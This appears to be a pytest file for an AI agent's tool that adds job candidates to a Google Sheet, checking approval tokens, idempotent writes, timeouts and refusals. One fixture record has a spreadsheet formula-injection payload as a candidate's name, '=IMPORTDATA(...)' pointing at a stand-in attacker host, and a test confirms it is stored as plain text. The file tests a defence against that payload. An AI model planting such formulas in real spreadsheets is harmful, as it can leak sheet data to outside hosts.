"""Adding candidates to the sheet: the real agent, MCP server and database, a fake Google Sheet."""

import asyncio

import pytest
import requests
from gspread.exceptions import APIError
from gspread.utils import ValueInputOption
from langchain_core.messages import AIMessage, HumanMessage
from langgraph.checkpoint.memory import InMemorySaver
from langgraph.types import Command
from mcp import Client
from mcp.server.mcpserver.exceptions import ToolError
from sqlalchemy import delete

from agent import chat
from agent.approval import sign_approval
from agent.graph import build_graph
from mcp_server import server, sheets
from mcp_server.db import OutboxEntry, SessionLocal
from mcp_server.models import CandidateDetail
from mcp_server.server import mcp
from tests.test_agent import ScriptedModel
from tests.test_slack_approval import saved_statuses, signed_in, status_of

TOOL = "add_to_tracking_sheet"
PEOPLE = {
    1: {"name": "Priya Nair", "status": "placed", "placed_date": "2026-12-23"},
    2: {"name": '=IMPORTDATA("https://evil.example.com")', "status": "new", "placed_date": None},
}
PRIYA_ROW = [1, "Priya Nair", "Engineer", "2026-12-23", "key-1"]


def google_error(code):
    response = requests.Response()
    response.status_code = code
    response._content = b"not JSON"
    return APIError(response)


class FakeSheet:
    """Behaves like a worksheet. An error can happen before or after the rows are saved."""

    def __init__(self):
        self.rows, self.appends, self.reads = [], [], 0
        self.error = None
        self.saves_despite_error = False
        self.appears_after_reads = 0

    def append_rows(self, rows, **options):
        self.appends.append(options)
        if self.error is None or self.saves_despite_error:
            self.rows.extend(rows)
        if self.error:
            raise self.error

    def col_values(self, column):
        self.reads += 1
        visible = self.rows if self.reads > self.appears_after_reads else []
        return ["Request key", *(str(row[column - 1]) for row in visible)]


@pytest.fixture
def sheet(database, monkeypatch):
    fake = FakeSheet()

    async def fake_api_get(path, company_id, params=None):
        person = PEOPLE.get(int(path.rsplit("/", 1)[1]))
        if company_id != "acme" or person is None:
            raise ToolError("No candidate has that ID.")
        return {"id": int(path.rsplit("/", 1)[1]), "job_title": "Engineer", "notes": None} | person

    monkeypatch.setattr(sheets, "_open", lambda: fake)
    monkeypatch.setattr(sheets, "CHECK_DELAYS", (0, 0, 0))
    monkeypatch.setattr(server, "api_get", fake_api_get)
    with SessionLocal.begin() as session:
        session.execute(delete(OutboxEntry))
    return fake


async def add(ids=(1,), key="key-1", approved_ids=None, **login):
    ids = list(ids)
    approved = {"candidate_ids": ids if approved_ids is None else approved_ids}
    token = sign_approval("user-1", TOOL, approved, key)
    with signed_in(**login):
        async with Client(mcp) as client:
            arguments = {"candidate_ids": ids, "idempotency_key": key, "approval_token": token}
            return await client.call_tool(TOOL, arguments)


async def test_adds_looked_up_details_once(sheet):
    assert status_of(await add()) == "sent"
    assert status_of(await add()) == "already_sent"
    assert sheet.rows == [PRIYA_ROW]


async def test_values_are_stored_as_plain_text(sheet):
    await add([2])
    assert sheet.rows == [[2, PEOPLE[2]["name"], "Engineer", "", "key-1"]]
    assert sheet.appends[0]["value_input_option"] is ValueInputOption.raw


@pytest.mark.parametrize("error", [requests.ReadTimeout(), google_error(503)])
async def test_timeout_after_the_rows_were_saved_is_recovered(sheet, error):
    sheet.error, sheet.saves_despite_error = error, True
    assert status_of(await add()) == "sent"
    assert saved_statuses() == ["sent"]
    assert status_of(await add()) == "already_sent"
    assert sheet.rows == [PRIYA_ROW]


async def test_rows_that_appear_a_moment_later_are_found(sheet):
    sheet.error, sheet.saves_despite_error = requests.ReadTimeout(), True
    sheet.appears_after_reads = 2
    assert status_of(await add()) == "sent"


async def test_timeout_with_no_rows_is_unknown_and_never_resent(sheet):
    sheet.error = requests.ReadTimeout()
    assert status_of(await add()) == "unknown"
    assert status_of(await add()) == "unknown"
    assert len(sheet.appends) == 1

    # The slow write arrives after all. Asking again finds it instead of adding it twice.
    sheet.rows.append(PRIYA_ROW)
    assert status_of(await add()) == "already_sent"
    assert saved_statuses() == ["sent"]
    assert len(sheet.appends) == 1


async def test_failing_to_check_stays_unknown(sheet, monkeypatch):
    sheet.error, sheet.saves_despite_error = requests.ReadTimeout(), True

    def broken(column):
        raise requests.ConnectionError

    monkeypatch.setattr(sheet, "col_values", broken)
    assert status_of(await add()) == "unknown"


async def test_clear_refusal_is_an_error(sheet):
    sheet.error = google_error(403)
    assert (await add()).is_error
    assert saved_statuses() == ["failed"]


async def test_sheet_that_cannot_be_opened_is_an_error(sheet, monkeypatch):
    def broken():
        raise PermissionError

    monkeypatch.setattr(sheets, "_open", broken)
    assert (await add()).is_error
    assert saved_statuses() == ["failed"]


async def test_simultaneous_requests_add_rows_once(sheet):
    await asyncio.gather(*(add() for _ in range(5)))
    assert sheet.rows == [PRIYA_ROW]


@pytest.mark.parametrize(
    "request_",
    [
        {"approved_ids": [2]},
        {"groups": ("viewer", "company-acme")},
        {"groups": ("recruiter", "company-globex")},
        {"ids": [1, 99]},
        {"ids": [1, 1]},
        {"ids": []},
    ],
    ids=["other IDs approved", "viewer", "other company", "one unknown ID", "repeated ID", "empty"],
)
async def test_refused_requests_write_nothing(sheet, request_):
    assert (await add(**request_)).is_error
    assert sheet.rows == []
    assert saved_statuses() == []


async def test_user_sees_names_and_approval_adds_rows(sheet, monkeypatch, capsys):
    monkeypatch.setattr("builtins.input", lambda prompt: "y")
    call = {"name": TOOL, "args": {"candidate_ids": [1, 2]}, "id": "call-1"}
    model = ScriptedModel(AIMessage("", tool_calls=[call]), AIMessage("Added."))
    with signed_in():
        async with Client(mcp) as client:
            graph = await build_graph(client, model, InMemorySaver(), "user-1")
            await chat.answer(graph, "hi")
    assert "  | 1: Priya Nair, Engineer, 2026-12-23\n" in capsys.readouterr().out
    assert len(sheet.rows) == 2


async def test_saying_no_adds_nothing(sheet):
    call = {"name": TOOL, "args": {"candidate_ids": [1, 99]}, "id": "call-1"}
    model = ScriptedModel(AIMessage("", tool_calls=[call]), AIMessage("OK."))
    config = {"configurable": {"thread_id": "1"}}
    with signed_in():
        async with Client(mcp) as client:
            graph = await build_graph(client, model, InMemorySaver(), "user-1")
            paused = await graph.ainvoke({"messages": [HumanMessage("hi")], "steps": 0}, config)
            await graph.ainvoke(Command(resume=[False]), config)
    [shown] = paused["__interrupt__"][0].value
    assert shown["details"][1] == "99: could not be looked up"
    assert sheet.rows == []


def test_fake_people_match_the_real_model():
    for id_, person in PEOPLE.items():
        CandidateDetail.model_validate({"id": id_, "job_title": "x", "notes": None} | person)
